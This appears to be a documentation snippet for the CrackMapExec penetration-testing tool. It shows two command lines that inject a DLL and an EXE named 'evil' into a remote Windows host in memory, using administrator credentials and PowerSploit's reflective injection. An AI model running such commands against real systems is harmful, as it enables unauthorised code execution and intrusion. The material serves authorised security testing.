#EXE/DLL Injection
CrackMapExec automates injecting PEs and DLLs in memory using PowerSploit's ```Invoke-ReflectivePEInjection``` script, in the following example we're injecting a DLL ```evil.dll```:

```
python crackmapexec.py 172.16.112.130 -u Administrator -p P@ssw0rd --inject dll --path ~/evil.dll
```

and an EXE ```evil.exe```:
```
python crackmapexec.py 172.16.112.130 -u Administrator -p P@ssw0rd --inject exe --path ~/evil.exe
```